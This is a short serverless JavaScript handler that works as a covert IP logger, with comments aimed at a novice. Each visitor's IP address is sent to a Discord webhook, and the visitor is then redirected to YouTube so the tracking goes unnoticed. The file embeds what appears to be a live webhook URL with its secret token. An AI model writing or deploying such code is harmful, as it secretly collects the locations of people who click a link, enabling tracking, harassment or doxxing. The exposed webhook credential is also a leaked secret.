export default async function handler(req, res) {
  // This part grabs their IP address
  const ip = req.headers['x-forwarded-for'] || "Unknown";

  // This is the "Phone Number" you copied from Discord
  const myDiscord = "https://discord.com/api/webhooks/1496599488477794515/KqdZWOWZHMlZumlghmw_djjWOblJ9qWkLWws_uAkQlYAmDy1piGlkLsXEr_zUD4wTcgC";

  // This sends the IP to your Discord channel
  await fetch(myDiscord, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ content: `Someone clicked! IP: ${ip}` })
  });

  // This sends the person to YouTube so they don't see anything weird
  res.redirect('https://youtube.com');
}
